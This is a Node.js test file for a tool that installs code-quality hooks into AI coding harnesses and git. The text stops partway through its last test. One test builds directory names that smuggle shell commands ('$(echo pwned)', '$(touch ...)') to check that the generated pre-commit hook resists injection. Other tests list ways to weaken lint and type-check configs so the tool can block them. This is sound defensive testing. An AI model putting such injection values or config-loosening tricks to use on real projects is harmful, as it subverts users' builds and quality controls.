import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { LOCK_NAME, withConfigLock, writeConfigAtomic } from '../src/config-io.mjs';
import { parseRatchetConfig } from '../src/contracts.mjs';
import {
  CURRENT_ENGINE_GEN, approveConfig, initConfig, maybeAutoEvolveRepo, relPath, runCheck, tightenConfig,
} from '../src/core.mjs';
import { classifyRatchetConfigEdit } from '../src/config-diff.mjs';
import { classifyToolchainConfigEdit } from '../src/guards/toolchain-config.mjs';
import { measureSlopAndDuplicates } from '../src/guards/slop.mjs';
import { checkAntiGaming, measureDirectiveBudget, recordApprovedConfig } from '../src/surgery.mjs';
import {
  GLOBAL_HARNESSES,
  installAllHarnesses,
  installGitHook,
  installHarness,
  uninstallGitHook,
  uninstallHarness,
} from '../src/hooks/installer.mjs';
import { recordSessionTouch, resolveSessionHookScope } from '../src/hooks/sessions.mjs';
import { resolveGitDir } from '../src/env-paths.mjs';
import { walkSourceFiles } from '../src/repo-walk.mjs';
import { evaluateLayout, measureLayout, reconcileLayoutBaseline } from '../src/arch/layout.mjs';
import { readRepoStats, recordRunStats } from '../src/telemetry/stats.mjs';

const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const CLI_PATH = path.join(REPO_ROOT, 'bin', 'code-ratchet.mjs');
const CHECK_META_PATH = path.join(REPO_ROOT, 'scripts', 'check-meta.mjs');

async function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'code-ratchet-secops-'));
  try {
    return await fn(dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

function runCli(args, options = {}) {
  return spawnSync(process.execPath, [CLI_PATH, ...args], {
    encoding: 'utf8',
    cwd: options.cwd ?? REPO_ROOT,
    env: options.env ?? process.env,
    input: options.input ?? '',
  });
}

function initGitRepo(dir) {
  fs.mkdirSync(dir, { recursive: true });
  execFileSync('git', ['init'], { cwd: dir, stdio: 'ignore' });
  execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: dir, stdio: 'ignore' });
  execFileSync('git', ['config', 'user.name', 'Test User'], { cwd: dir, stdio: 'ignore' });
}

test('O-01: uninstall guards against removed/unknown positional args and never wipes global harnesses', async () => {
  await withTempDir(tmp => {
    const fakeHome = path.join(tmp, 'home');
    const repo = path.join(tmp, 'repo');
    initGitRepo(repo);
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome };

    installHarness('claude', { homeDir: fakeHome });
    installHarness('cursor', { homeDir: fakeHome });
    assert.ok(fs.existsSync(path.join(fakeHome, '.claude', 'commands', 'ratchet.md')));
    assert.ok(fs.existsSync(path.join(fakeHome, '.cursor', 'commands', 'ratchet.md')));

    // 1. uninstall removed targets, git, or typo positional arg crashes early (non-zero) and leaves global harnesses intact
    for (const badArg of ['copilot', 't3code', 'opencode', 'droid', 'cline', 'windsurf', 'kiro', 'gemini', 'git', 'cluade', 'nonexistent-target']) {
      const badRes = runCli(['uninstall', badArg], { cwd: repo, env });
      assert.notEqual(badRes.status, 0, `uninstall ${badArg} must fail`);
      assert.equal(fs.existsSync(path.join(fakeHome, '.claude', 'commands', 'ratchet.md')), true);
      assert.equal(fs.existsSync(path.join(fakeHome, '.cursor', 'commands', 'ratchet.md')), true);
    }

    // 3. bare uninstall without --all must not wipe global harnesses
    const bareRes = runCli(['uninstall'], { cwd: repo, env });
    assert.notEqual(bareRes.status, 0);
    assert.equal(fs.existsSync(path.join(fakeHome, '.claude', 'commands', 'ratchet.md')), true);
    assert.equal(fs.existsSync(path.join(fakeHome, '.cursor', 'commands', 'ratchet.md')), true);

    // 4. uninstall --all removes global harnesses
    const allRes = runCli(['uninstall', '--all'], { cwd: repo, env });
    assert.equal(allRes.status, 0, allRes.stderr);
    assert.equal(fs.existsSync(path.join(fakeHome, '.claude', 'commands', 'ratchet.md')), false);
    assert.equal(fs.existsSync(path.join(fakeHome, '.cursor', 'commands', 'ratchet.md')), false);
  });
});

test('O-05 + O-11: install --git-hook --link links runtime, and CI=false/CI=0 are falsy', async () => {
  await withTempDir(tmp => {
    const fakeHome = path.join(tmp, 'home');
    const repo = path.join(tmp, 'repo');
    initGitRepo(repo);
    fs.writeFileSync(path.join(repo, 'tsconfig.json'), '{}');
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(repo, 'src', 'a.ts'), 'export const a: any = 1;\n');
    initConfig(repo);
    execFileSync('git', ['add', '.'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'init'], { cwd: repo, stdio: 'ignore' });

    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome };
    const linkRes = runCli(['install', '--git-hook', '--link', repo], { env });
    assert.equal(linkRes.status, 0, linkRes.stderr);
    const runtimeRoot = path.join(fakeHome, '.code-ratchet', 'runtime');
    assert.ok(fs.lstatSync(runtimeRoot).isSymbolicLink(), 'install --git-hook --link must symlink managed runtime');

    // Clean up legacy `any` so auto-tighten can trigger when CI is false/0
    fs.writeFileSync(path.join(repo, 'src', 'a.ts'), 'export const a: number = 1;\n');
    const ciTrue = runCli(['check', repo, '--json'], { env: { ...env, CI: 'true' } });
    assert.equal(ciTrue.status, 0, ciTrue.stderr);
    assert.equal(JSON.parse(ciTrue.stdout).autoTightened, 0, 'CI=true must be read-only');

    const ciFalse = runCli(['check', repo, '--json'], { env: { ...env, CI: 'false' } });
    assert.equal(ciFalse.status, 0, ciFalse.stderr);
    assert.ok(JSON.parse(ciFalse.stdout).autoTightened >= 1, 'CI=false must not disable auto-tighten');
  });
});

test('B-02: CLI hook subcommand fails open with exit 0 and valid allow JSON', async () => {
  await withTempDir(tmp => {
    const env = { ...process.env, CODE_RATCHET_HOME: path.join(tmp, 'home') };
    const cases = [
      { args: ['hook', '--harness', 'antigravity', '--bad-flag'], expectedStdout: '{}\n' },
      { args: ['hook', '--harness', 'cursor', '--bad-flag'], expectedStdout: '{}\n' },
      { args: ['hook', '--harness', 'opencode', '--bad-flag'], expectedStdout: '{}\n' },
      { args: ['hook', '--harness', 'cline', '--bad-flag'], expectedStdout: '{}\n' },
      { args: ['hook', '--harness', 'invalid-harness'], expectedStdout: '{}\n' },
      { args: ['hook', '--event', 'pre-edit', '--harness', 'antigravity', '--bad-flag'], expectedStdout: '{"decision":"allow"}\n' },
      { args: ['hook', '--harness', 'claude'], input: '{broken json', expectedStdout: '' },
    ];
    for (const tc of cases) {
      const res = runCli(tc.args, { input: tc.input ?? '{}', env });
      assert.equal(res.status, 0, `expected exit 0 for ${tc.args.join(' ')}, got ${res.status}: ${res.stderr}`);
      assert.equal(res.stdout, tc.expectedStdout, `unexpected stdout for ${tc.args.join(' ')}`);
    }
  });
});

test('E-01 + S-04 + O-02 + O-03 + O-09 + O-10: installer hardening and self-runtime safety', async () => {
  await withTempDir(tmp => {
    const fakeHome = path.join(tmp, 'home');
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome };

    // 1. Copy-mode runtime includes plugin.json, hooks.json, assets/, and prunes stale files
    const runtimeRoot = path.join(fakeHome, '.code-ratchet', 'runtime');
    const staleFile = path.join(runtimeRoot, 'src', 'stale-old-module.mjs');
    fs.mkdirSync(path.dirname(staleFile), { recursive: true });
    fs.writeFileSync(staleFile, '// stale\n');

    installHarness('claude', { homeDir: fakeHome, link: false });
    assert.ok(fs.existsSync(path.join(runtimeRoot, 'plugin.json')));
    assert.ok(fs.existsSync(path.join(runtimeRoot, 'hooks.json')));
    assert.ok(fs.existsSync(path.join(runtimeRoot, 'assets', 'logo.svg')));
    assert.equal(fs.existsSync(staleFile), false, 'copyDirRecursive must prune stale files on upgrade');

    // E-01: Stop hooks route to scripts/stop-hook.mjs instead of bin/code-ratchet.mjs hook
    const claudeCfg = JSON.parse(fs.readFileSync(path.join(fakeHome, '.claude', 'settings.json'), 'utf8'));
    const stopCmd = claudeCfg.hooks.Stop[0].hooks[0].command;
    assert.ok(stopCmd.includes('stop-hook.mjs'), `expected stop-hook.mjs in ${stopCmd}`);
    assert.ok(!stopCmd.includes('bin/code-ratchet.mjs hook'), `unexpected heavy CLI in ${stopCmd}`);

    // O-02: Running install --link from inside ~/.code-ratchet/runtime must NOT self-delete / ELOOP
    const selfInstall = spawnSync(
      process.execPath,
      [path.join(runtimeRoot, 'bin', 'code-ratchet.mjs'), 'install', '--antigravity', '--link'],
      { encoding: 'utf8', env }
    );
    assert.equal(selfInstall.status, 0, selfInstall.stderr);
    assert.ok(fs.existsSync(path.join(runtimeRoot, 'bin', 'code-ratchet.mjs')), 'self runtime must remain intact');
    assert.ok(fs.existsSync(path.join(fakeHome, '.gemini', 'config', 'plugins', 'code-ratchet', 'plugin.json')));

    // O-03: Codex TOML updates existing hooks = false in-place under [features] without duplicate keys
    const codexCfgPath = path.join(fakeHome, '.codex', 'config.toml');
    fs.mkdirSync(path.dirname(codexCfgPath), { recursive: true });
    fs.writeFileSync(codexCfgPath, 'model = "gpt-5"\n\n[features]\nfoo = true\nhooks = false\n');
    installHarness('codex', { homeDir: fakeHome });
    const codexToml = fs.readFileSync(codexCfgPath, 'utf8');
    const hooksLines = codexToml.split('\n').filter(l => /^\s*hooks\s*=/.test(l));
    assert.deepEqual(hooksLines, ['hooks = true'], `expected single hooks = true line, got ${JSON.stringify(hooksLines)}`);

    // O-03: installAllHarnesses isolates per-target failure (invalid target does not abort others)
    const batchRes = installAllHarnesses(['claude', 'opencode', 'cursor', 'codex', 'antigravity'], { homeDir: fakeHome });
    assert.equal(batchRes.failed.length, 1);
    assert.equal(batchRes.failed[0].target, 'opencode');
    assert.equal(batchRes.installed.length, GLOBAL_HARNESSES.length);

    // S-04: installGitHook uses $(git rev-parse --show-toplevel) and single-quoted bin path
    const repo = path.join(tmp, 'repo-with-$(echo pwned)');
    initGitRepo(repo);
    const pwnMarker = path.join(tmp, 'pwned-by-shell');
    const evilBinDir = path.join(tmp, `bin-$(touch ${pwnMarker})`);
    fs.mkdirSync(evilBinDir, { recursive: true });
    const fakeBin = path.join(evilBinDir, 'code-ratchet.mjs');
    fs.writeFileSync(fakeBin, '#!/usr/bin/env node\nprocess.exit(0);\n');
    installGitHook(repo, { homeDir: fakeHome, binPath: fakeBin });
    const preCommitText = fs.readFileSync(path.join(repo, '.git', 'hooks', 'pre-commit'), 'utf8');
    assert.ok(preCommitText.includes('$(git rev-parse --show-toplevel'), 'Git hook must resolve repo root dynamically');
    assert.ok(!preCommitText.includes(repo), 'Git hook must not embed raw repoRoot in double quotes');
    execFileSync('sh', [preCommitText.startsWith('#!') ? path.join(repo, '.git', 'hooks', 'pre-commit') : ''], {
      cwd: repo,
      stdio: 'ignore',
    });
    assert.equal(fs.existsSync(pwnMarker), false, 'Shell injection in binPath must not execute');
  });
});

test('O-05: installGitHook and uninstallGitHook support git worktrees and core.hooksPath', async () => {
  await withTempDir(tmp => {
    const fakeHome = path.join(tmp, 'home');
    const mainRepo = path.join(tmp, 'main-repo');
    initGitRepo(mainRepo);
    fs.writeFileSync(path.join(mainRepo, 'README.md'), 'hi\n');
    execFileSync('git', ['add', '.'], { cwd: mainRepo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'init'], { cwd: mainRepo, stdio: 'ignore' });

    const wtDir = path.join(tmp, 'wt-feature');
    execFileSync('git', ['worktree', 'add', wtDir, '-b', 'feature'], { cwd: mainRepo, stdio: 'ignore' });
    const installWt = installGitHook(wtDir, { homeDir: fakeHome });
    assert.ok(fs.existsSync(installWt.path));
    const unWt = uninstallGitHook(wtDir);
    assert.equal(unWt.removed, true);

    // core.hooksPath (e.g. Husky)
    const huskyRepo = path.join(tmp, 'husky-repo');
    initGitRepo(huskyRepo);
    execFileSync('git', ['config', 'core.hooksPath', '.husky'], { cwd: huskyRepo, stdio: 'ignore' });
    const installHusky = installGitHook(huskyRepo, { homeDir: fakeHome });
    assert.equal(installHusky.path, path.join(huskyRepo, '.husky', 'pre-commit'));
    assert.ok(fs.existsSync(installHusky.path));
    assert.equal(uninstallGitHook(huskyRepo).removed, true);
    assert.equal(fs.existsSync(installHusky.path), false);
  });
});

test('B-10 + S-12: config lock token ownership, partial-lock TOCTOU protection, and atomic write cleanup', async () => {
  await withTempDir(tmp => {
    const lockPath = path.join(tmp, LOCK_NAME);

    // 1. Fresh empty/partial lock file must NOT be treated as stale immediately
    fs.writeFileSync(lockPath, '');
    assert.throws(
      () => withConfigLock(tmp, () => {}, { timeoutMs: 80, staleMs: 30_000 }),
      err => err?.code === 'LOCK_TIMEOUT'
    );
    fs.rmSync(lockPath, { force: true });

    // 2. Owner token protects against deleting another process's newly acquired lock
    let observedToken = null;
    withConfigLock(tmp, () => {
      const lockObj = JSON.parse(fs.readFileSync(lockPath, 'utf8'));
      observedToken = lockObj.token;
      assert.equal(typeof observedToken, 'string');
      assert.ok(observedToken.length >= 8);
      // Simulate external process taking over lock with a different token
      fs.writeFileSync(lockPath, JSON.stringify({ pid: process.pid, token: 'other-owner-token', createdAt: Date.now() }));
    });
    assert.ok(fs.existsSync(lockPath), 'finally must not delete lock owned by another token');
    assert.equal(JSON.parse(fs.readFileSync(lockPath, 'utf8')).token, 'other-owner-token');
    fs.rmSync(lockPath, { force: true });

    // 3. writeConfigAtomic cleans tmp file on failure and does not fall back to non-atomic write
    const dirTarget = path.join(tmp, 'dir-as-target');
    fs.mkdirSync(dirTarget);
    assert.throws(() => writeConfigAtomic(dirTarget, { version: 1 }));
    const leftovers = fs.readdirSync(tmp).filter(f => f.endsWith('.tmp'));
    assert.deepEqual(leftovers, [], 'writeConfigAtomic must clean up temporary files on error');
  });
});

test('S-05 + O-07: resolveGitDir rejects fake gitdir targets and bypassed stats record timestamped recent entry', async () => {
  await withTempDir(tmp => {
    const fakeRepo = path.join(tmp, 'fake-repo');
    const decoyDir = path.join(tmp, 'decoy-target');
    fs.mkdirSync(fakeRepo, { recursive: true });
    fs.mkdirSync(decoyDir, { recursive: true });
    fs.writeFileSync(path.join(fakeRepo, '.git'), `gitdir: ${decoyDir}\n`);
    assert.equal(resolveGitDir(fakeRepo), null, 'resolveGitDir must reject gitdir missing HEAD/objects/commondir');

    // Real worktree gitdir (has HEAD + commondir) is accepted
    const realRepo = path.join(tmp, 'real-repo');
    initGitRepo(realRepo);
    fs.writeFileSync(path.join(realRepo, 'a.txt'), '1\n');
    execFileSync('git', ['add', '.'], { cwd: realRepo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'init'], { cwd: realRepo, stdio: 'ignore' });
    const wt = path.join(tmp, 'real-wt');
    execFileSync('git', ['worktree', 'add', wt, '-b', 'wt-branch'], { cwd: realRepo, stdio: 'ignore' });
    assert.ok(resolveGitDir(wt), 'resolveGitDir must accept valid git worktree');

    const fakeHome = path.join(tmp, 'home');
    const stats = recordRunStats(realRepo, {
      source: 'hook',
      bypassed: true,
      detail: 'retry cap reached',
      errors: ['[ts-empty-catch] src/a.ts: 1 > 0'],
      noUndefSkippedReason: 'oxlint-missing',
      homeDir: fakeHome,
    });
    assert.equal(stats.hookBypassed, 1);
    assert.equal(stats.lastNoUndefSkippedReason, 'oxlint-missing');
    assert.equal(stats.recent[0].kind, 'bypassed');
    assert.ok(typeof stats.recent[0].at === 'string' && stats.recent[0].at.length > 0);
    const afterNonJs = recordRunStats(realRepo, {
      source: 'hook',
      blocked: false,
      noUndefSkippedReason: 'no-target-files',
      homeDir: fakeHome,
    });
    assert.equal(
      afterNonJs.lastNoUndefSkippedReason,
      'oxlint-missing',
      'no-target-files must not overwrite oxlint-missing'
    );
    const reread = readRepoStats(realRepo);
    assert.equal(reread.recent[0].kind, 'bypassed');
    assert.equal(reread.lastNoUndefSkippedReason, 'oxlint-missing');
    const gitTmpFiles = fs.readdirSync(path.join(realRepo, '.git')).filter(f => f.endsWith('.tmp'));
    assert.deepEqual(gitTmpFiles, []);
  });
});

test('O-08: sessions expire immediately on dead PID/PPID and unowned dirty files are never skipped', async () => {
  await withTempDir(tmp => {
    const repo = path.join(tmp, 'repo');
    initGitRepo(repo);
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(repo, 'src', 'a.ts'), 'export const a = 1;\n');
    fs.writeFileSync(path.join(repo, 'src', 'b.ts'), 'export const b = 1;\n');

    // 1. Explicit dead ownerPid session expires immediately even within 30m TTL
    recordSessionTouch(repo, 'dead-sess', [path.join(repo, 'src', 'a.ts')], { ownerPid: 99999999 });
    const dirtyAll = new Set(['src/a.ts', 'src/b.ts']);
    const afterDead = resolveSessionHookScope(repo, 'cursor-sess', dirtyAll);
    assert.equal(afterDead.skipCheck, false);
    assert.equal(afterDead.hasOtherActiveSessions, false);
    assert.deepEqual([...afterDead.scopedChanged].sort(), ['src/a.ts', 'src/b.ts']);

    // 2. Default session (no explicit ownerPid) stays alive without storing ephemeral sh -c process.ppid, and expires at 30m TTL
    const t0 = 1_700_000_000_000;
    recordSessionTouch(repo, 'sh-wrapped-sess', [path.join(repo, 'src', 'a.ts')], { now: t0 });
    const whileFresh = resolveSessionHookScope(repo, 'qa-sess', new Set(['src/a.ts']), { now: t0 + 10_000 });
    assert.equal(whileFresh.skipCheck, true);
    const after31m = resolveSessionHookScope(repo, 'qa-sess', new Set(['src/a.ts']), { now: t0 + 31 * 60 * 1000 });
    assert.equal(after31m.skipCheck, false, 'default session must expire after 30m TTL');

    // 3. Live ownerPid session owns src/a.ts, while src/b.ts is dirty from non-PreToolUse harness -> must NOT skipCheck!
    recordSessionTouch(repo, 'live-sess', [path.join(repo, 'src', 'a.ts')], { ownerPid: process.pid });
    const partialScope = resolveSessionHookScope(repo, 'cursor-sess', dirtyAll);
    assert.equal(partialScope.skipCheck, false, 'unowned dirty files must never be skipped');
    assert.equal(partialScope.hasOtherActiveSessions, true);
    assert.deepEqual([...partialScope.scopedChanged], ['src/b.ts']);

    // 4. Live session owns ALL dirty files -> read-only Q&A session may skip
    const onlyAScope = resolveSessionHookScope(repo, 'qa-sess', new Set(['src/a.ts']));
    assert.equal(onlyAScope.skipCheck, true);
    assert.equal(onlyAScope.hasOtherActiveSessions, true);
  });
});

test('O-12: check-meta script verifies manifests, zero dependencies, and hook script paths', () => {
  const res = spawnSync(process.execPath, [CHECK_META_PATH], { encoding: 'utf8', cwd: REPO_ROOT });
  assert.equal(res.status, 0, res.stderr);
  assert.match(res.stdout, /\[check-meta\] PASS/);
});

test('P1 #9: checkAntiGaming and directiveBudget cover test/ files and allow after approve', async () => {
  await withTempDir(tmp => {
    const repo = path.join(tmp, 'repo');
    initGitRepo(repo);
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    fs.mkdirSync(path.join(repo, 'test'), { recursive: true });
    fs.writeFileSync(path.join(repo, 'src', 'app.mjs'), 'export const add = (a, b) => a + b;\n');
    fs.writeFileSync(
      path.join(repo, 'test', 'app.test.mjs'),
      "import assert from 'node:assert/strict';\nassert.equal(1 + 1, 2);\n"
    );
    initConfig(repo);
    execFileSync('git', ['add', '.'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'init'], { cwd: repo, stdio: 'ignore' });

    // Positive: adding ratchet-ignore-file in test/ is blocked by [anti-gaming] in full and changedOnly check
    fs.writeFileSync(
      path.join(repo, 'test', 'app.test.mjs'),
      "// ratchet-ignore-file\nimport assert from 'node:assert/strict';\nassert.equal(1 + 1, 2);\n"
    );
    const blockedFull = runCheck(repo, { readOnly: true });
    assert.equal(blockedFull.ok, false);
    assert.ok(blockedFull.errors.some(e => e.includes('[anti-gaming]') && e.includes('test/app.test.mjs')));

    const blockedHook = runCheck(repo, { changedOnly: true, isHook: true, readOnly: true });
    assert.equal(blockedHook.ok, false);
    assert.ok(blockedHook.errors.some(e => e.includes('[anti-gaming]') && e.includes('test/app.test.mjs')));

    // Negative: approveConfig records directiveBudget for test/app.test.mjs and subsequent check passes
    approveConfig(repo);
    const cfg = JSON.parse(fs.readFileSync(path.join(repo, '.ratchet.json'), 'utf8'));
    assert.equal(cfg.directiveBudget?.['test/app.test.mjs']?.ignoreFile, true);
    const afterApprove = runCheck(repo, { readOnly: true });
    assert.equal(afterApprove.ok, true, `expected pass after approve, got: ${afterApprove.errors.join('; ')}`);
  });
});

test('P1 #10: toolchain-config blocks override removal/downgrade, Biome groups, tsconfig scope, mypy strict family, and non-string newRaw', () => {
  // (a) ESLint/Oxlint overrides: removing strict override & new override downgrading top-level error -> warn
  const eslintOld = JSON.stringify({
    rules: { 'no-explicit-any': 'error' },
    overrides: [{ files: ['src/**/*.ts'], rules: { 'no-console': 'error' } }],
  });
  const eslintDropOverride = JSON.stringify({ rules: { 'no-explicit-any': 'error' }, overrides: [] });
  assert.equal(classifyToolchainConfigEdit('.eslintrc.json', eslintOld, eslintDropOverride).allow, false);
  const eslintChangeGlob = JSON.stringify({
    rules: { 'no-explicit-any': 'error' },
    overrides: [{ files: ['src/only-one.ts'], rules: { 'no-console': 'error' } }],
  });
  assert.equal(classifyToolchainConfigEdit('.eslintrc.json', eslintOld, eslintChangeGlob).allow, false);
  const eslintDowngradeOverride = JSON.stringify({
    rules: { 'no-explicit-any': 'error' },
    overrides: [
      { files: ['src/**/*.ts'], rules: { 'no-console': 'error' } },
      { files: ['src/legacy/**'], rules: { 'no-explicit-any': 'warn' } },
    ],
  });
  assert.equal(classifyToolchainConfigEdit('.eslintrc.json', eslintOld, eslintDowngradeOverride).allow, false);
  // Reverse: adding stricter override is allowed
  const eslintTightenOverride = JSON.stringify({
    rules: { 'no-explicit-any': 'error' },
    overrides: [
      { files: ['src/**/*.ts'], rules: { 'no-console': 'error' } },
      { files: ['src/strict/**'], rules: { 'no-undef': 'error' } },
    ],
  });
  assert.equal(classifyToolchainConfigEdit('.eslintrc.json', eslintOld, eslintTightenOverride).allow, true);

  // (b) Biome group-level "off", group recommended: false, rules.all: false
  const biomeOld = JSON.stringify({ linter: { rules: { recommended: true, all: true, correctness: { recommended: true } } } });
  assert.equal(
    classifyToolchainConfigEdit('biome.json', biomeOld, JSON.stringify({ linter: { rules: { recommended: true, all: true, correctness: 'off' } } })).allow,
    false
  );
  assert.equal(
    classifyToolchainConfigEdit(
      'biome.json',
      biomeOld,
      JSON.stringify({ linter: { rules: { recommended: true, all: true, correctness: { recommended: false } } } })
    ).allow,
    false
  );
  assert.equal(
    classifyToolchainConfigEdit(
      'biome.json',
      biomeOld,
      JSON.stringify({ linter: { rules: { recommended: true, all: false, correctness: { recommended: true } } } })
    ).allow,
    false
  );

  // (c) tsconfig include / files narrowing or clearing
  const tsOld = JSON.stringify({ compilerOptions: { strict: true }, include: ['src', 'lib'] });
  assert.equal(classifyToolchainConfigEdit('tsconfig.json', tsOld, JSON.stringify({ compilerOptions: { strict: true }, include: ['src'] })).allow, false);
  assert.equal(classifyToolchainConfigEdit('tsconfig.json', tsOld, JSON.stringify({ compilerOptions: { strict: true }, include: [] })).allow, false);
  assert.equal(
    classifyToolchainConfigEdit('tsconfig.json', JSON.stringify({ compilerOptions: { strict: true } }), JSON.stringify({ compilerOptions: { strict: true }, files: ['src/a.ts'] })).allow,
    false
  );
  // Reverse: expanding include is allowed
  assert.equal(
    classifyToolchainConfigEdit('tsconfig.json', tsOld, JSON.stringify({ compilerOptions: { strict: true }, include: ['src', 'lib', 'scripts'] })).allow,
    true
  );

  // (d) mypy strict = true implied sub-flags
  const mypyOld = '[tool.mypy]\nstrict = true\n';
  assert.equal(
    classifyToolchainConfigEdit('pyproject.toml', mypyOld, '[tool.mypy]\nstrict = true\ndisallow_untyped_defs = false\n').allow,
    false
  );
  assert.equal(
    classifyToolchainConfigEdit('pyproject.toml', mypyOld, '[tool.mypy]\nstrict = true\nwarn_return_any = false\n').allow,
    false
  );
  // Reverse: explicitly affirming strict sub-flag true is allowed
  assert.equal(
    classifyToolchainConfigEdit('pyproject.toml', mypyOld, '[tool.mypy]\nstrict = true\ndisallow_untyped_defs = true\n').allow,
    true
  );

  // (e) non-string newRaw fails closed
  assert.equal(classifyToolchainConfigEdit('tsconfig.json', tsOld, undefined).allow, false);
  assert.equal(classifyToolchainConfigEdit('tsconfig.json', tsOld, 123).allow, false);
});

test('P1 #11: withConfigLock throws LOCK_TIMEOUT on unremovable stale lock dir and atomically reclaims dead-PID lock', async () => {
  await withTempDir(tmp => {
    const repoDirLock = path.join(tmp, 'repo-dir-lock');
    fs.mkdirSync(repoDirLock, { recursive: true });
    const dirLockPath = path.join(repoDirLock, LOCK_NAME);
    fs.mkdirSync(dirLockPath);
    const past = new Date(Date.now() - 120_000);
    fs.utimesSync(dirLockPath, past, past);

    const start = Date.now();
    assert.throws(
      () => withConfigLock(repoDirLock, () => 'never', { timeoutMs: 80, staleMs: 1000 }),
      err => err?.code === 'LOCK_TIMEOUT'
    );
    assert.ok(Date.now() - start < 2000, 'LOCK_TIMEOUT must terminate promptly without spinning');

    // Dead PID stale lock file is safely reclaimed via atomic rename + unlink
    const repoDeadPid = path.join(tmp, 'repo-dead-pid');
    fs.mkdirSync(repoDeadPid, { recursive: true });
    fs.writeFileSync(
      path.join(repoDeadPid, LOCK_NAME),
      JSON.stringify({ pid: 99999999, token: 'dead', createdAt: Date.now() })
    );
    const out = withConfigLock(repoDeadPid, () => 'acquired', { timeoutMs: 500, staleMs: 60_000 });
    assert.equal(out, 'acquired');
    const leftovers = fs.readdirSync(repoDeadPid).filter(f => f.startsWith(LOCK_NAME));
    assert.deepEqual(leftovers, [], 'no lock or stale tombstone files should remain');
  });
});

test('P1 #12: measureDirectiveBudget and checkAntiGaming safely skip missing and >2 MiB files', async () => {
  await withTempDir(tmp => {
    const repo = path.join(tmp, 'repo');
    initGitRepo(repo);
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    const hugeFile = path.join(repo, 'src', 'huge.js');
    const missingFile = path.join(repo, 'src', 'vanished.js');
    fs.writeFileSync(hugeFile, `${'// ratchet-ignore-file\n'}${'a'.repeat(2 * 1024 * 1024 + 64)}`);
    const normalFile = path.join(repo, 'src', 'ok.js');
    fs.writeFileSync(normalFile, '// ratchet-ignore-file\nexport const x = 1;\n');

    const budget = measureDirectiveBudget(repo, [missingFile, hugeFile, normalFile], relPath);
    assert.equal(budget['src/ok.js']?.ignoreFile, true);
    assert.equal(budget['src/huge.js'], undefined);
    assert.equal(budget['src/vanished.js'], undefined);

    const errors = checkAntiGaming(repo, [missingFile, hugeFile], { antiGaming: { enabled: true } }, null, relPath);
    assert.deepEqual(errors, []);
  });
});

test('Installer hardening: symlink & 0600 mode preservation, grouped hook preservation, no-op uninstall', async () => {
  await withTempDir(tmp => {
    const fakeHome = path.join(tmp, 'home');
    fs.mkdirSync(fakeHome, { recursive: true });

    // writeTextAtomic preserves symlinks and 0600 permissions (never breaks dotfiles symlink or relaxes 0600 -> 0644)
    const dotfilesDir = path.join(tmp, 'dotfiles');
    fs.mkdirSync(dotfilesDir, { recursive: true });
    const realClaudeSettings = path.join(dotfilesDir, 'claude-settings.json');
    fs.writeFileSync(realClaudeSettings, JSON.stringify({
      apiKeyHelper: 'secret-cmd',
      hooks: {
        PreToolUse: [
          {
            matcher: 'Bash',
            hooks: [
              { type: 'command', command: 'user-pre-bash-audit' },
              { type: 'command', command: 'node /old/code-ratchet/scripts/pre-edit-hook.mjs --harness claude' },
            ],
          },
        ],
      },
    }, null, 2));
    fs.chmodSync(realClaudeSettings, 0o600);
    const claudeDir = path.join(fakeHome, '.claude');
    fs.mkdirSync(claudeDir, { recursive: true });
    const claudeSettingsLink = path.join(claudeDir, 'settings.json');
    fs.symlinkSync(realClaudeSettings, claudeSettingsLink);

    installHarness('claude', { homeDir: fakeHome });
    assert.equal(fs.lstatSync(claudeSettingsLink).isSymbolicLink(), true, 'dotfiles symlink must not be severed');
    if (process.platform !== 'win32') {
      assert.equal(fs.statSync(realClaudeSettings).mode & 0o777, 0o600, '0600 permission must be preserved');
    }

    // 3. Nested matcher group with sibling user custom hook preserves the user hook on both install and uninstall
    const afterInstallClaude = JSON.parse(fs.readFileSync(realClaudeSettings, 'utf8'));
    const bashGroup = afterInstallClaude.hooks.PreToolUse.find(g => g.matcher === 'Bash');
    assert.ok(bashGroup, 'existing matcher group with sibling user hook must remain');
    assert.deepEqual(bashGroup.hooks, [{ type: 'command', command: 'user-pre-bash-audit' }]);
    assert.ok(afterInstallClaude.hooks.PreToolUse.some(g => JSON.stringify(g).includes('code-ratchet')));

    const unClaude1 = uninstallHarness('claude', { homeDir: fakeHome });
    assert.equal(unClaude1.removed, true);
    const afterUninstallClaude = JSON.parse(fs.readFileSync(realClaudeSettings, 'utf8'));
    assert.deepEqual(afterUninstallClaude.hooks.PreToolUse, [
      { matcher: 'Bash', hooks: [{ type: 'command', command: 'user-pre-bash-audit' }] },
    ]);
    assert.equal(afterUninstallClaude.hooks.Stop, undefined);
    if (process.platform !== 'win32') {
      assert.equal(fs.statSync(realClaudeSettings).mode & 0o777, 0o600, '0600 permission must remain preserved after uninstall');
    }

    // 4. No-op uninstall does NOT rewrite untouched files and reports removed: false
    const past = new Date(Date.now() - 60_000);
    fs.utimesSync(realClaudeSettings, past, past);
    const claudeMtimeBefore = fs.statSync(realClaudeSettings).mtimeMs;
    const unClaude2 = uninstallHarness('claude', { homeDir: fakeHome });
    assert.equal(unClaude2.removed, false);
    assert.equal(fs.statSync(realClaudeSettings).mtimeMs, claudeMtimeBefore, 'no-op Claude uninstall must not rewrite settings.json');

    const codexCfg = path.join(fakeHome, '.codex', 'config.toml');
    fs.mkdirSync(path.dirname(codexCfg), { recursive: true });
    fs.writeFileSync(codexCfg, 'model = "gpt-5.4"\n', { mode: 0o600 });
